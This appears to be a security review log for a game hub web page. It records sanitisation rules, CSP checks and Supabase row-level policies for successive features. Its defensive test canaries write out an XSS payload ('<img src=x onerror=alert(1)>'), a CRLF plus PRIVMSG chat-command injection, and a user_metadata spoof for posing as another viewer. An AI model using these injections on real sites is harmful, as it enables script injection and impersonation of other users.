- The summary/episode wording is built from page-owned phrases and counts; the only snapshot text shown is the
  chronicle line itself (text node) and, in options, a hero name.
- Checked: ?state=empty/fail/stale, ?mock=chronicle, ?mock=crowd, ?open=1 and ?mock=chronicle&away=6 with no page errors;
  the hostile `<img src=x onerror=alert(1)>` line renders as literal text (no `<img>` or `[onerror]` element), also
  as a hero filter value after a store-and-reload; innerHTML/outerHTML/eval counts unchanged from HEAD.

## H24 - the finder (page-local search)

- New input `#finderInput` and results list built ONLY with `el()`/`textContent`; a hero named `<img src=x onerror=alert(1)>` renders as text in the results (checked: 0 `<img>` in the list).
- No new fetch, origin, storage key, or CSP change (CSP byte-identical). No new innerHTML/outerHTML/insertAdjacentHTML/eval/new Function - grep shows only the two legacy page-owned-constant sites.
- A result chooses its target by integer (`data-fi`, `data-bi`, `#moment-<n>`); the only selector strings built are `[data-fi="<int>"]` / `[data-bi="<int>"]` from `| 0` integers. Snapshot strings are never used as URL, selector, src, href or style.
- The `/` shortcut is ignored when the event target is INPUT/TEXTAREA/SELECT/contentEditable, so it cannot steal typing from the guild chat.

## H25 - the Night Watch

- Presentation only: one class on `<html>`, CSS does the work. No new fetch, origin, `connect-src`, or CSP change (CSP byte-identical).
- New JS touches no snapshot value: `applyWatch()` sets `classList` and two fixed page-owned strings via `textContent`. No innerHTML/outerHTML/insertAdjacentHTML/eval/new Function added (counts unchanged from HEAD).
- One new storage key, `bellmire.watch.v1`, per-browser, never sent anywhere. It is read through `ctrlStrip`, length-capped, and compared to the single literal `"watch"`; the stored value is never used as a URL, selector, src, href or style. Verified: a stored `<img src=x onerror=alert(1)>` is ignored; a throwing `localStorage` leaves the full page.
- Hostile hero name `<img src=x onerror=alert(1)>` renders as literal text in the watch layout (Chronicle and Bands): 0 `<img>` elements, 0 alert calls, no page errors. `?state=empty|fail|stale`, `?mock=chronicle|crowd|bands|fallen`, `?open=1` all pass with and without `?watch=1`, at 1280 and 390, with no horizontal scroll.
- The page remains read-only; the toggle writes nothing outside this browser.

## H22 - the first minute (welcome block)

- Static copy lives in index.html; the single live line is built in `paintWelcome()` with `el()`/`textContent` only. The
  snapshot values it can show are numbers, a lore tier name from the page's own frozen lore, and one Chronicle line
  (attacker-controlled text: textContent only, capped at 140 characters, `overflow-wrap: anywhere`).
- No snapshot value is a URL, src, href or style. The doors carry a page-owned `data-door` id, `cleanTab()`-stripped and
  matched against the `TABS` whitelist before it selects a tab.
- localStorage key `bellmire.welcome.v1` holds only the literal `seen`; the value read back is control-stripped, capped and
  compared to that one literal before it decides anything. Storage that throws leaves the welcome showing.
- CSP byte-identical. No new fetch, no new origin, no viewer write path, no new innerHTML.

## H26 - journal fields from the publisher (D60)
New snapshot-controlled inputs: Chronicle row `day`, `kind`, `who`. Handling: `day` -> integer 0..999999 or null; `kind` -> /^[a-z0-9][a-z0-9_-]{0,23}$/ or ""
(anything else is untagged); `who` -> array of at most 6 strings, control chars stripped, 40 chars each. They are re-validated after the localStorage
round trip, rendered only via el() (textContent), never used as URL/src/href/style/class. `kind` only selects among page-owned topic tests. No CSP change,
no new fetch/origin, no write path. Hostile check: `?mock=journal` plants `<img src=x onerror=alert(1)>` in a `who` entry and a `kind` value - literal text / ignored.

## H27 - remembered town rolls (`bellmire.rolls.v1`)
New client-side store only: up to 100 normalized roll rows / 48 h / 60 KB in localStorage, read-only, per browser. Roll fields (`by`, `what`,
`result`, `cost`) are viewer-controlled text; they are re-validated after the storage round trip (normalizeRolls, control-char strip, `at` must match
an ISO regex else dropped, tier only via the page-owned TIER_ALIAS whitelist, face integer 1..20) and reach the DOM only through rollEntry() ->
el()/textContent. Crit/fumble classification picks a CSS class from page-owned constants; no roll field is ever a URL/src/href/style/selector. The
tally is computed counts rendered as text. No CSP change, no new fetch/origin, no write path. Hostile check: `?mock=roll` plants
`<img src=x onerror=alert(1)>` as a roller; a hand-tampered store with markup in by/what/tier/at also renders as literal text. Storage failures degrade to live-only.

## H28 - hero deep link (#hero-N)
- Only the URL fragment is read, and only if it matches `^hero-\d{1,10}$` (anything else beginning `hero-` simply matches nobody). The integer is only COMPARED to the same hash computed for each hero in the snapshot: never a selector, URL, src, href, style or markup. A hostile hero name yields a number; its sheet renders through el()/textContent (verified with `<img src=x onerror=alert(1)>`: no img element, no dialog, 0 page errors).
- The copy control writes a page-built string (page address + `#hero-` + integer) to the clipboard. No new fetch, origin or write path. CSP unchanged.

## H29 - the Shops tab (2026-11-16)

New surface: `renderShops(p)` in `web/app.js`, panel `#shops` in `web/index.html`, CSS appended to `style.css`.

- Every shop, item, cargo, order, walker and rarity string reaches the DOM only through `el()` (textContent). No innerHTML in the new code.
- No snapshot value is a URL, src, href, selector or style. A rarity string is matched to the page-owned set `SHOP_RARITY` before it picks a CSS class (`rar-<name>`); anything else gets no class and is shown as text. The shop glyph is chosen by a regex on the name but only from the `ICON_SET` whitelist (anvil or stall).
- CSP unchanged. No new fetch, no new origin. Item icons (D73, `assets/icons/items/`) are NOT used yet: they are not under `web/`, and drawing one means building an image path from a snapshot key. That would need a page-owned key whitelist and copied assets - flagged for supervisor review, not done.
- Payload gate: `KNOWN_V` now accepts "5". Contract read defensively: `p.shops[].stock`, `p.caravan` (or `p.trader`), `p.orders`. Absent fields give an honest "not published yet" state.
- Canary: `?mock=shops` (mixed levels, caravan present, hostile shop/item/cargo/order/rarity strings) and `?mock=shops1` (every shop level 1). The `<img onerror>`, `<b>` and `<script>` strings render as literal text; verified headless with zero dialogs and zero injected elements.

## H30 - Satchel tab: the only place a snapshot string LEAVES the page
Buttons send a chat command over the existing H6/H8 IRC socket. Built only by satCommand(): verb from a fixed table + one argument with all control chars (C0, DEL, C1, U+2028/9) replaced by spaces, whitespace collapsed, capped 80. No CR/LF can reach the socket, the message always starts with our verb (never "/" or a bare IRC line). Rate-limited 1.2 s; requires sign-in; stone needs a double press. Canary: ?mock=satchel has <img onerror> names and a name with CRLF + "PRIVMSG"; verified as text and single-line. CSP unchanged (byte-identical), no new scope, no innerHTML in the new code.

## H31 - the Season tab (2026-11-16)
- A fifteenth tab, read-only. It ranks `p.heroes` + `p.fallen` four ways (deepest, earned, died hardest,
  lived longest). No new fetch, no storage, no network, no CSP change, no new icon (reuses delve/coin/death/town).
- Every name, class, killer and number reaches the DOM only via `el()`/`textContent`; `coat()` takes the name as a
  hash input only. The bar fill is a CSSOM number clamped 0..1. No snapshot value is a URL, src, href, class or style.
- Optional fields read defensively (`earned|gold_earned|total_gold|lifetime_gold`, `days_alive|age_days|lived_days|age`,
  `born_day|joined_day|enlisted_day`); a board without data says so instead of guessing.
- Tested: `?mock=season` (full season, hostile name/class/killer), `season0` (empty), `season3` (v3, no age fields).
  Hostile `<img onerror>` renders as literal text, no dialog, no page errors.

## C-55 / C-61 rarity frame (2026-11-16)
`SHOP_RARITY` is now a Map from known rarity strings to page-owned class slugs
(common, uncommon, rare, very-rare, legendary, artifact; legacy "epic" aliases to very-rare).
"very rare" contains a space, so the snapshot string is never used as a class: only the slug
from the map is. Unknown values (including `<x>`) produce no class and render as text only.
The hub reads the stored `rarity` key and never bands anything by cost (C-61). No CSP change.

## H32 - the Twitch-shaped shell, the rail and the live stage (layout only)

Mr. E, 16 Nov: "make the hub feel like you are navigating on twitch." Reading: Twitch's navigation
grammar, not its colours or brand. **No new data, no new fetch, no CSP change.** Every invariant above
is unchanged; what this adds:

- **Shell (pass 1).** `index.html` is now a fixed top bar plus three columns (rail / stage / chat
  column). The page itself does not scroll (H13); the rail, the stage and the chat column each scroll
  inside themselves. Overlay and Night watch keep their old flow layouts.
- **The rail (pass 2)** is a `role="listbox"` (NOT a tablist) of `role="group"` / `role="option"`
  entries, roving tabindex, Up/Down/Home/End to move, Enter/Space to pick. It is built in
  `renderRail()` from `p.heroes` and `p.parties`, which the page already holds. Every name and line is
  set through `el()` / textContent. `sigil(name)` only hashes a name to choose a known drawing. The
  HP and LIVE fills are CSSOM numbers. The selection (`railSel`) is a JS variable holding a lower-cased
  name that is only ever COMPARED against snapshot names - never used in a selector, URL, src, href or
  style; DOM entries are addressed by an integer index the page owns (`data-ri`). The collapsed state is
  one whitelisted localStorage value (`bellmire.rail.v1` = `min` | `full`).
- **The live stage** (new first tab "Live") reuses `heroSheet()` / `partyCard()` and adds an info row
  and a Follow toggle that calls the existing `setMyHero()` (the H11 pin). No other state is added.
- **Colour.** One new functional colour: `--live` (a red LIVE dot and badge), used for nothing else.
- No `innerHTML` was added anywhere in this item; the only `innerHTML` in the file is still the
  page-owned `renderNothing` template.

### H32 pass 3 - the guild chat column

The H8 native chat moved from tab fourteen into a persistent right column (same element ids, same
code). **Still strictly opt-in**: nothing contacts `wss://irc-ws.chat.twitch.tv` until the viewer presses
"Open the guild chat"; reading is anonymous; sending still needs the viewer's own sign-in. Every incoming
line still renders through `el()` / textContent (`?mock=chat` hostile line renders as literal text, no
dialog). The `chat` tab and its `<section>` were removed (the column replaces them). New stored state: one
whitelisted localStorage value, `bellmire.chatcol.v1` = `min` | `full` (the collapse choice). No CSP change.

### H32 pass 4 - item pictures: the whitelist rule extended from a glyph id to a file path

Supervisor sign-off (2026-11-16 20:05 CT, docs/WORK_PLAN.md) with four conditions, all met:

- **The rule.** A snapshot item NAME never becomes a URL. `itemIconFile(name)` control-strips, collapses
  whitespace and lower-cases the name, looks it up in `ITEM_ICONS` (a `Map`), and builds the path from the
  Map's page-constant value (`"icons/items/" + "ring/architect_ring" + ".webp"`). A miss returns `""` and the
  card falls through to the whitelisted SVG glyph `loot` - never a guessed path, never a broken `<img>`.
  No `onerror` handler anywhere (the page is el()-only; onerror is markup). `alt` is set as text. The one
  `<img>` is created with `document.createElement`, `width`/`height` attributes, `loading="lazy"`.
- **CSP unchanged.** `img-src 'self' data:` already serves a same-origin file. No host added.
- **1. Derived thumbnails, one size.** 160 px WebP (q85) = 2x the largest displayed box (80 px, the hover
  preview; the grid box is 64 px). **Measured: 463 files, 2,038,188 bytes (1.94 MB) of images; the directory
  with the manifest is 2.12 MB. Budget 6 MB.** The originals (22,302,016 bytes) are untouched.
- **2. One command.** `python3 web/tools/make_item_icons.py [--commit <art-sha>]` reads `assets/icons/items/`
  and `data/items.json` (read-only), writes `web/icons/items/`, exits non-zero if over 6 MB.
- **3. Generated whitelist.** The same script writes `web/icons/items/_manifest.json` (source commit
  `7c9b90f93a19089e0c39cca310ed35c703caad12`, thumb size, byte total, file list, name map, conflicts) and
  rewrites the block between the `ITEM_ICONS:BEGIN/END` markers in `app.js` from it. 462 names, one name clash
  ("Scarglass Ring": `ring/scar_ring` kept, `ring/scarglass_ring` dropped, recorded in the manifest).
  Re-run it when the art lane regenerates; nothing is hand-typed.
- **4. Fixed boxes.** Every picture sits in a fixed 64 px (80 px in the preview) square, so a lazy image cannot
  reflow the grid; the stage scrolls internally.
- Preview = an overlay inside the card; Bestiary and Lore became browse cards (no new data). Rarity is a
  frame (border), never a fill.
- Note: shop stock goods (pies, brooms) are not in `data/items.json` equipment, so they honestly show the glyph;
  only items that have art (rings, hats, boots, cloaks, gloves, amulets, banners) show a picture.

## H32 pass 5 (polish) - no security surface change
Added a skip link (constant href "#stageScroll"), three key shortcuts ("[", "]", "g") that only toggle page-owned layout state or focus the rail, a scrollIntoView on the active tab (an id from the TABS constant) and CSS. No snapshot value reaches a selector, URL, src, href or style; no new innerHTML; no new storage key; CSP meta unchanged.

## System 41 section 1 - chamber-holder Bestiary (2026-11-27)
New surface: <img src="icons/beasts/<key>.webp"> where <key> comes ONLY from the generated BEAST_DEX constant (web/tools/make_bestiary.py); a snapshot value can only select which listed key is drawn (hero.beasts keys are looked up with hasOwnProperty, never concatenated into a path). Snapshot strings (mechanic, drops, counts) reach the DOM through el()/textContent; verified with a hostile mechanic and drop name. Silhouette is CSS only. No new innerHTML, storage key or CSP change (img-src 'self' already allows it). Undiscovered beasts' names are excluded from the finder.

## H33 - the room at the inn: Supabase Auth (Twitch) + the hub_actions queue (28 Nov 2026)

The hub now signs viewers in and WRITES. Everything above still holds; this adds to it.

- **No CSP change.** Sign-in is a top-level navigation to `<supabase>/auth/v1/authorize?provider=twitch&flow_type=pkce...`
  (navigation is not governed by connect-src) and the code exchange, refresh, logout and settings probe are `fetch` calls to
  the one Supabase origin connect-src already lists. No SDK, no new script, no new origin. The CSP meta is byte-identical.
- **Keys.** Only the publishable key and the viewer's own session reach web/. The session ({access_token, refresh_token,
  expires_at, user}) is kept in `localStorage["bellmire.auth"]` (per-viewer convenience, wrapped in try/catch) and the PKCE
  verifier in `sessionStorage`. The token is never rendered, logged or put in a URL. Residual risk: an XSS would read it -
  which is why the strict CSP and the el()-only rule are the wall. No service key, no secret, ever.
- **Flow.** PKCE (S256), so no token ever appears in the URL; `?code=` is stripped with `history.replaceState` on return.
  The sign-in button is shown only when `/auth/v1/settings` reports `external.twitch === true`; otherwise the page says
  sign-in is not switched on. It never offers a button that leads to a Supabase error page.
- **RLS is the authority** (policy assumed, in `docs/hub/hub_actions_schema.sql`, NOT yet applied to the live project):
  `hub_actions` has RLS on; authenticated users may SELECT only rows whose `twitch_id` equals their own Twitch id, read from `auth.identities` by a SECURITY DEFINER function `private.my_twitch_id()`, and INSERT only with that same `twitch_id`, `status='queued'`, `result is null`, under a
  20-queued-rows backlog cap; there is NO update or delete policy, and anon has none. `kind` is a CHECK whitelist and `args`
  is size-bounded in the database, so a page that is tampered with still cannot file anything the table forbids. The page
  sends a `viewer_login` for display only; the engine must key on `twitch_id`, never on that string.
- **An action is a request.** The page shows queued/done/refused only from the `status` column the engine writes, maps any
  other value to "Unknown", and says in words that a filed request is not a result. The "15-30 seconds" note is carried.
- **DOM.** Display name, snapshot hero fields, queue `kind`/`args`/`result` all go through `el()`/textContent; verified with a
  hostile display name (`<img src=x onerror=alert(1)>`) and a hostile engine `result` string - both render as text, zero
  injected elements, no dialog. No innerHTML added (the two page-owned sites are unchanged). No browser dialog is used;
  "specialize" asks for a second press instead.
- **Login button.** The page's own teal chip reading "Log in with Twitch". No purple, no glyph, no wordmark.
- **Needs doing outside web/** (not this lane): enable the Twitch provider + redirect URL allow-list in Supabase; apply the
  schema; the game engine polls `status='queued'` with the service key and writes `status`/`result`.

### H33b - RLS identity source corrected (28 Nov 2026, 01:5x CT)
Self-caught flaw in the H33 proposal: it compared `twitch_id` to `auth.jwt() -> 'user_metadata' ->> 'provider_id'`. `user_metadata`
is user-writable (`auth.updateUser`), so a signed-in viewer could set it to another viewer's Twitch id and read or file as them.
`docs/hub/hub_actions_schema.sql` now derives the id from `auth.identities` through `private.my_twitch_id()` (SECURITY DEFINER,
empty search_path, execute granted to `authenticated` only, returns only the caller's own id). `twitch_id` default and both
policies use it. **Still NOT applied to the live project** (not this lane); whoever applies it must apply THIS version, and should
test with a second account that `updateUser({data:{provider_id:'x'}})` changes nothing. No web/*.js, CSS or CSP change.

### H41 - live policy verified read-only; refresh no longer drops a session on a network error (28 Nov 2026, 17:5x CT)
Read-only SQL against the live project (pg_policies, information_schema, auth tables; nothing written): `hub_actions` carries exactly the two
policies in `docs/hub/hub_actions_schema.sql` (`hub_actions_select_own` SELECT, `hub_actions_insert_own` INSERT, both `authenticated`),
the insert check requires `twitch_id = private.my_twitch_id()`, `status='queued'`, `result IS NULL` and a backlog under 20, and
`private.my_twitch_id()` is the SECURITY DEFINER / empty-search_path version reading `auth.identities`. `twitch_id` defaults to that function,
so the page never sends it. So the "RLS not applied" line in H33b is OUT OF DATE: it IS applied. `auth.users` = 2 (both Twitch identities).
NOT verified: the `updateUser({data:{provider_id}})` spoof test with a second account, and a real insert from a signed-in browser.
Page change: `token()` in app.js wipes the stored session only when the sign-in server REFUSES the refresh token (HTTP 4xx); a timeout or
dropped connection keeps it. No new origin, no CSP change, no new innerHTML, no secret (AUTH_KEY decodes to role `anon`).

## H42 (28 Nov 2026, 18:5x CT) - My Room write path checked against the LIVE table
Read off the live project with read-only SQL, not off the schema file:
- `hub_actions_kind_check` allows: wear, dye, sell, buy, respec, reroll, specialize, party_invite, party_join, party_leave.
  The page offers 9 of those 10; `sell` stays withheld because the engine refuses it in words. No page kind is outside the whitelist.
- Policies: `hub_actions_select_own` (twitch_id = private.my_twitch_id()); `hub_actions_insert_own` (own twitch_id, status queued,
  result null, fewer than 20 own queued rows). No update or delete policy. Grants to `authenticated`: INSERT, SELECT only.
- `twitch_id` is a column DEFAULT (private.my_twitch_id()); the page never sends it, so a viewer cannot name another viewer's id.
- args CHECK: jsonb object, <= 600 bytes. The page caps each value at 60 chars, at most 2 values.
- Page change: a local pre-check at 20 queued rows and a plain-words message for a 403 (the live policy refuses the 21st).
  RLS remains the authority; the pre-check is courtesy only.
- NOT verified: the updateUser({data:{provider_id}}) spoof test with a second account (needs a real second Twitch session).
- No CSP change. No secret in web/ (the key in app.js is the anon-role publishable JWT).

## System 43 ladder (app.js v21, 29 Nov 2026 03:40 CT)
`rank_feed` is untrusted like every snapshot value. Letters are checked against the LADDER_LETTERS whitelist and only ever chosen, never used as a class/id/URL/src/style; hero names pass cleanName() and reach the DOM only through el()/textContent; numbers are coerced with n0() and floored/clamped; by_key is read into a Map (a "__proto__" key cannot pollute) and capped at 400 rows; the progress bar sets a clamped number through the CSSOM custom property --xp. No new origin, no CSP change, no write. innerHTML sites unchanged (still the two page-owned ones).

## Party card (app.js v23, 29 Nov 2026)
No new fetch, origin or CSP change; no new table. Reuses the H33 write path (`send()` -> POST /hub_actions) for the three party kinds already in `hub_actions_kind_check`. New inputs: a typed viewer name (stripped of a leading @ and whitespace, must match /^[A-Za-z0-9_]{1,25}$/ client-side, sent as `args.who`; the engine strips and validates again, RLS is still the authority), and snapshot `parties` member names (rendered by the existing partyCard via el()/textContent). Hero names offered in a datalist are `option.value` only. Kick/disband/solo/muster are deliberately NOT offered: they are not queue kinds in the engine or the DB CHECK. An action stays a request: the card shows only the engine's status/result column. No innerHTML added (sites remain 258 and 304).

## H56 - profile widget: persistent sign-in/out in the header (30 Nov 2026)

The header now has a third grid column holding a persistent profile widget (`#profileWidget`).
The widget uses the **same** Supabase Auth session and the **same** `login()`, `logout()`, `who()`
functions the Room tab already manages (H33 IIFE). No new auth flow, no new endpoint, no new CSP
origin.

### DOM surface
- Signed out (Twitch provider enabled): one `<button>` ("Sign In"), built with `el()`, wired to
  `login()` via `addEventListener`. No snapshot data involved.
- Signed in: `<span class="pw-name">` showing `who()` (the display_name from the viewer's own
  `user_metadata`, rendered through `el()` / `textContent` — same path the Room uses), a separator
  dot, and a `<button>` ("Sign Out") wired to `logout()`.
- Provider not enabled or still probing: widget is empty (`replaceChildren()` clears it).
- `paintProfile()` runs on every `paint()` call, so every auth state change updates it.

### Why this stays safe
- **No innerHTML**: `paintProfile()` uses `el()` exclusively. `replaceChildren()` clears the
  widget; `append()` adds the new nodes. The display name goes through `who()` → `textContent`.
  innerHTML sites remain at lines 259 and 305 (page-owned strings only), unchanged.
- **No snapshot field as URL/src/href/style**: the widget contains only text nodes and buttons.
  No images, no links, no dynamic styles.
- **No new CSP origin**: the widget triggers no fetch. Auth endpoints are already in connect-src
  from H33.
- **No new secret**: the widget reads `session` (already in the IIFE scope). `AUTH_KEY` and `KEY`
  are both publishable, non-secret values as documented.
- **XSS via hostile display name**: a Twitch display name is capped at 25 chars by Twitch; it
  reaches the DOM through `el("span", "pw-name", who())` → `textContent`. Even a name like
  `<script>alert(1)</script>` would render as literal text.

### CSS changes
- `header.hero` grid changed from `auto 1fr` to `auto 1fr auto` (base and wider-screens).
- New classes: `.profile-widget`, `.pw-signin`, `.pw-name`, `.pw-sep`, `.pw-signout`.
  Mobile breakpoint at 460px tightens gap and caps name width at 90px.
- `style.css?v=18` bumped to `v=19`.

### No CSP change
CSP meta tag is unchanged.

### What the supervisor should check before republishing
1. `?state=empty` — widget should show "Sign In" (or be empty if provider probe fails).
2. `?state=fail` — widget should be empty (no session, no auth probe success).
3. `?mock=chronicle` / `?mock=crowd` — widget should show "Sign In" (session is separate from mock data).
4. The existing Room sign-in still works; signing in via the header widget or the Room tab
   produces the same session state.
5. Try a hostile display name (the mock doesn't cover this; needs a real Twitch account with
   special characters in the display name).

## H58 - quest starters: town-first quests tied to named works features (30 Nov 2026)

The State tab now displays **starter quests** from C-299 (8 quests tied to town works features).
Data comes from `LORE_FROZEN.quest_starters` (baked at build time) with a future-proof fallback
to `t.quest_starters` from the snapshot when the game starts publishing it.

### Data shape
Each quest entry: `{ name, desc, reward_text, level_req, works }`.
`works` is a "family.feature" string resolved to display labels via the page-owned
`WORKS_LABELS` and `FEATURE_LABELS` dicts. `level_req` is a numeric town level.

### DOM surface
- `<h3>` heading "Starter quests" with `<small id="stQuestsTag">` for the subtitle.
- `<ul class="st-quests" id="stQuests">` containing `<li class="qs-row">` items.
- Each row: `<div class="bld-body">` with `<span>` children for name, works label, and
  availability tag. Expandable rows add a `<div class="qs-details">` with desc and reward.
- Expandable rows have `click` and `keydown` listeners toggling `.open` class and
  `aria-expanded` attribute (same pattern as H57 special tiers).

### Why this stays safe
- **No innerHTML**: every quest field reaches the DOM through `el()` exclusively.
  `cleanName().trim().slice(0, N)` sanitises each string before `el()` sets `textContent`.
  Lengths capped: name 80, desc 200, reward_text 140, works raw 60, works label 40.
  innerHTML sites remain at lines 259 and 305 (page-owned strings only), unchanged.
- **No snapshot field as URL/src/href/style**: quest fields are rendered as text nodes only.
  `works` is split on "." and looked up in page-owned label dicts — never used as a URL,
  attribute value, or style property.
- **No new CSP origin**: no fetch added. LORE_FROZEN is baked into app.js; the snapshot
  fallback uses the existing Supabase fetch.
- **No eval, no document.write**: none added. The comment on line 11 still holds.
- **Object key enumeration**: `Object.keys(qsData)` iterates quest IDs. Keys starting with
  "_" are skipped. Each value is type-checked (`typeof q === "object"`). No prototype
  pollution: the data comes from a JSON literal (LORE_FROZEN) or `JSON.parse` (snapshot).
- **Numeric safety**: `level_req` is coerced with `+q.level_req`, checked with
  `Number.isFinite`, floored, and clamped to `Math.max(1, ...)`.
- **XSS via hostile quest name**: a name like `<script>alert(1)</script>` renders as literal
  text through `el("span", "qs-name", name)` → `textContent`. Verified in Playwright test.
- **Sort stability**: quests sorted by availability (available first) then by level_req.
  No user-controlled sort key.

### CSS changes
- 17 new rules in style.css for `.st-quests`, `.qs-row`, `.qs-name`, `.qs-works`, `.qs-tag`,
  `.qs-details`, `.qs-desc`, `.qs-reward`, and the expandable arrow pseudo-element.
- `style.css?v=19` bumped to `v=20`.

### LORE_FROZEN changes
- `LORE_SRC_SHA` updated from `h57_special_tiers_see` to `h58_quest_starters`.
- `quest_starters` object (8 entries, ~1923 chars) inserted into the LORE_FROZEN literal.

### No CSP change
CSP meta tag is unchanged.

### innerHTML count
13 occurrences in app.js — 2 actual uses (lines 259 and 305, page-owned strings only),
11 are comments documenting the invariant. Same count as H57.

### What the supervisor should check before republishing
1. `?state=empty` — quest starters section should not appear (no level = no quests).
2. With mock data at level 5: 6 quests show "available", 2 show "needs town level N".
3. Click an expandable quest row — description and reward should slide open.
4. Hostile quest name test: inject `<script>` tags — they render as escaped text.
5. `?state=fail` — page shows "out of reach", quest section hidden.


---

## H59 — quest board (daily rotation of posted quests)

**Row**: H59 (TTN#24, System 18 / S220)
**Date**: 2026-11-30
**Files changed**: `web/index.html`, `web/style.css`, `web/app.js`

### What was added
The quest board shows up to 6 quests from the town's daily rotation, published by
`snapshot_pub.gd._quest_board_block()` (S220). Each quest displays title, rank badge
(F through S with colour-coded backgrounds), category label (small-caps), and an
italic flavour note. A meta line at the bottom shows the current day and the rank cap.

Data path: `p.quest_board > LORE_FROZEN.quest_board` (top-level payload field, not
inside `town`). Falls back to LORE_FROZEN when the snapshot has no `quest_board` key.

### HTML changes
- `<h3 class="st-h">The Quest Board <small id="stQBoardTag"></small></h3>` — heading
  with subtitle slot.
- `<ul class="st-qboard" id="stQBoard"></ul>` — the quest list container.
- `style.css?v=20` bumped to `v=21`.

### Rendering block (~50 lines in renderState)
- **Guard**: `if (lvl)` — quest board only renders when the town has a level (same
  guard as the rest of State tab content).
- **Data source**: `p.quest_board` (snapshot top-level) with LORE_FROZEN fallback.
  Both H58 (quest_starters) and H59 (quest_board) were corrected from `t.quest_board`
  to `p.quest_board` during this session — the publisher puts these at payload root,
  not inside `town`.
- Each quest: `cleanName().trim().slice(0, N)` on title (80), note (200), category (20),
  rank (4), rank_cap (4), subtitle (120). All reach DOM exclusively through `el()`.
- Rank badge class: `"qb-rank qb-rank-" + rank.toLowerCase()` — the rank is already
  cleaned/sliced to 4 chars, lowercase applied. CSS classes are pre-defined for f/e/d/c/b/a/s.
- Category label: looked up in `qbData.categories` dict (page-owned or LORE_FROZEN keys);
  falls back to `cat.charAt(0).toUpperCase() + cat.slice(1)` for unknown categories.
- Empty title quests are skipped (`if (!title) continue`).
- Empty posted array: shows "The board is bare. Check back soon." (page-owned string).
- Meta line: "day N · notes up to rank X" — both values are numeric/string-cleaned.

### Why this stays safe
- **No innerHTML**: every quest field reaches the DOM through `el()` exclusively.
  `cleanName().trim().slice(0, N)` sanitises each string before `el()` sets `textContent`.
  innerHTML sites remain at lines 259 and 305 (page-owned strings only), unchanged.
- **No snapshot field as URL/src/href/style**: quest fields are rendered as text nodes only.
  Rank is used as a CSS class suffix after cleaning/lowercasing — the class is pre-defined
  in the stylesheet; an unknown rank simply gets no special styling.
- **No new CSP origin**: no fetch added. LORE_FROZEN is baked into app.js; the snapshot
  fallback uses the existing Supabase fetch.
- **No eval, no document.write**: none added.
- **Object enumeration**: `posted` is verified as `Array.isArray`; each entry is type-checked
  (`typeof q === "object"`). `categories` is type-checked as an object before lookup.
- **Numeric safety**: `day` is coerced with `+qbData.day`, checked with `Number.isFinite`,
  floored. `rank_cap` is a string cleaned to 4 chars.
- **XSS via hostile quest title**: a title like `<img src=x onerror=alert(1)>` renders as
  literal text through `el("span", "qb-title", title)` → `textContent`. Verified in
  Playwright DOM-level test: 0 dangerous elements, 0 event handlers, 0 alert() dialogs.
  The `<colour>` canary renders angle brackets visibly.

### CSS changes
- 16 new rules for `.st-qboard`, `.qb-row`, `.qb-head`, `.qb-title`, `.qb-rank`,
  `.qb-rank-{f,e,d,c,b,a,s}`, `.qb-cat`, `.qb-note`, `.qb-meta`.
- Teal left border on each row (2px solid var(--teal)), gold badge for ranks A/S,
  grey for F, green for E, teal for D, dark gold for C, silver for B.

### LORE_FROZEN changes
- `LORE_SRC_SHA` updated from `h58_quest_starters` to `h59_quest_board`.
- `quest_board` object (6 sample quests, hub_text, categories, ~2200 chars) inserted
  into the LORE_FROZEN literal after `quest_starters`.

### Bug fix applied during H59
- Both `quest_board` and `quest_starters` are published at the **top level** of the
  snapshot payload by `snapshot_pub.gd` (line 201-202), not inside the `town` sub-object.
  The original H58 code read `t.quest_starters` (where `t = p.town || {}`), which would
  always fall through to LORE_FROZEN. Fixed to `p.quest_starters` and `p.quest_board`
  so live snapshot data is used when present.

### innerHTML count
14 occurrences in app.js — 2 actual uses (lines 259 and 305, page-owned strings only),
12 are comments documenting the invariant. +1 comment from H59 rendering block.

### What the supervisor should check before republishing
1. `?state=empty` — quest board should not appear (no data = no render).
2. `?state=fail` — page shows "out of reach", quest board hidden.
3. `?state=stale` — quest board shows LORE_FROZEN fallback data (6 quests).
4. With live snapshot at level 3+: 6 quests with rank badges and category labels.
5. Meta line shows "day N · notes up to rank X" from snapshot data.
6. Hostile quest title test: inject `<img src=x onerror=alert(1)>` — renders as text.
7. The `<colour>` canary test: angle brackets render literally in quest notes.


## H65 — UE_FAMILIES preview list fix (2026-12-01)

### What changed
- `UE_FAMILIES` preview fallback array (line 894) was missing 3 of 14 works families:
  `keep_works`, `mill_works`, `homes_works`. These families had data in LORE_FROZEN
  (from C-294/C-295) and labels in WORKS_LABELS (line 596) but were absent from the
  preview list, so their upgrade events never appeared when no live tier data was present
  (the current state — Supabase offline / LORE_FROZEN fallback active).
- Added the 3 missing families between `tavern_works` and `sites_works`.
- `LORE_SRC_SHA` updated from `h59_quest_board` to `h65_ue_families_fix`.
- `LORE_SRC_DATE` updated from `2026-11-30` to `2026-12-01`.

### Security impact
- **None.** No new innerHTML, no CSP change, no new external origins.
- The fix only adds 3 page-owned string literals to an existing array of page-owned strings.
- All data flow paths unchanged: LORE_FROZEN → el()/textContent only.

### innerHTML count
14 occurrences in app.js — 2 actual uses (lines 259 and 305, page-owned strings only),
12 are comments documenting the invariant. Unchanged from H59.

### Test hooks verified
- `?state=empty` — pass (no crash, honest empty state)
- `?state=fail` — pass (out of reach message)
- `?state=stale` — pass (LORE_FROZEN fallback active)
- `?mock=chronicle` — pass
- `?mock=crowd` — pass
- `?open=1` — pass


## H66 — LORE_FROZEN thickening: C-308 district_life + C-309 hour_cries (2026-12-01)

### What changed
- LORE_FROZEN `hour_cries` arrays thickened from 6→7 lines per slot (12 slots, +12 lines).
  New lines sourced from C-309 merged content in `data/lore_lines.json`.
- LORE_FROZEN `district_life` arrays thickened from 3→4 lines per slot (24 slots, +24 lines).
  New lines sourced from C-308 merged content in `data/lore_lines.json`.
- `LORE_SRC_SHA` updated from `h65_ue_families_fix` to `h66_lore_thicken_c308_c309`.
- `index.html` cache-bust: `app.js?v=26` → `app.js?v=27`.
- Total: 36 new string literals appended to existing LORE_FROZEN arrays.

### Security impact
- **None.** No new rendering code. No new innerHTML. No CSP change. No new external origins.
- All 36 new strings are page-owned string literals (lore flavour text).
- Existing rendering code picks lines by `day-of-epoch % array.length`, so the new 7th/4th
  entries are selected by the same el()/textContent path as existing entries.
- No snapshot field used as URL/src/href/style.

### innerHTML count
14 occurrences in app.js — 2 actual uses (lines 259 and 305, page-owned strings only),
12 are comments documenting the invariant. Unchanged from H65.

### Test hooks verified
- `?state=empty` — pass (no crash, honest empty state)
